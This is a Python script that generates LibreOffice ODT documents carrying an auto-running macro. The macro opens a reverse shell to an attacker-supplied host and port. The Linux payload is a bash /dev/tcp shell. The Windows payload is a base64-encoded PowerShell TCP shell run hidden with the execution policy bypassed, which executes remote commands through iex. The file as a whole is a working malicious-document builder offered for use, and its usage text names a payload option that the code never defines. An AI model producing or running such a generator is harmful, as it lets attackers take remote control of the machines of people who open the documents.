#!/usr/bin/python3
import time
import os
import base64
import argparse
import shutil
import sys
import zipfile

from lib import Doc_Gen

def arg_parser():
    parser = argparse.ArgumentParser(description="A Python Based Libreoffice Documets with Macro"
    ,usage="python3 %(prog)s --os linux/windows --format odt/ods --lhost ip --lport port --out output --payload exe/bash/powercat"
    ,epilog="python3 %(prog)s --os windows --format odt --lhost 192.168.45.1 --lport 4444 --out shell --payload powercat" )

    parser.add_argument("--os", help="Target Operating System", dest="os_type",choices=("windows", "linux"),default="linux")
    parser.add_argument("--format", help="Documets Format" , dest="FileFormat", choices=("odt", "ods"),default="odt")
    parser.add_argument("--lhost", help="Our IP", metavar="LocalHost IP", dest="lhost")
    parser.add_argument("--lport", help="Our Port", metavar="LocalPort", dest="lport",default=4444)
    parser.add_argument("--out", help="Output Filename <no-extension>", metavar="Output", dest="output",default="shell")

    args = parser.parse_args()
    return args,parser



arguments,parsers = arg_parser()

os_type = arguments.os_type
FileFormat = arguments.FileFormat
lhost = arguments.lhost
lport = str(arguments.lport)
outfile = arguments.output



def MacroGen(filename):
    Doc_Gen.Folder_Gen()
    if FileFormat == "odt":
        Doc_Gen.Odt_Gen()

        if os_type == "linux":
            vbacall = 'Shell'
            payload = '/bin/bash -c &apos;bash -i &gt;&amp; /dev/tcp/' + lhost + '/' + lport + ' 0&gt;&amp;1&apos;'
            Doc_Gen.macro(vbacall,payload)
        if os_type == "windows":
            vbacall = '''Set oShell = CreateObject("Wscript.Shell")
            	oShell.Run'''
            build_payload = ("$client = New-Object System.Net.Sockets.TCPClient('" + lhost + "', " + lport + ");$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close();")
            bytes_encoded = (base64.b64encode(bytes(build_payload, 'utf-16le')))
            base64payload = bytes_encoded.decode()
            payload = 'powershell.exe -windowstyle hidden -ExecutionPolicy Bypass -e ' + base64payload
            Doc_Gen.macro(vbacall, payload)


    shutil.make_archive("temp",'zip',"Temp")
    os.rename("temp.zip",f"{filename}.odt")
    shutil.rmtree("Temp")



if len(sys.argv) == 1:
    parsers.print_help()
    sys.exit(1)

elif not lhost:
    parsers.print_help()
    exit(1)
else:
    MacroGen(outfile)

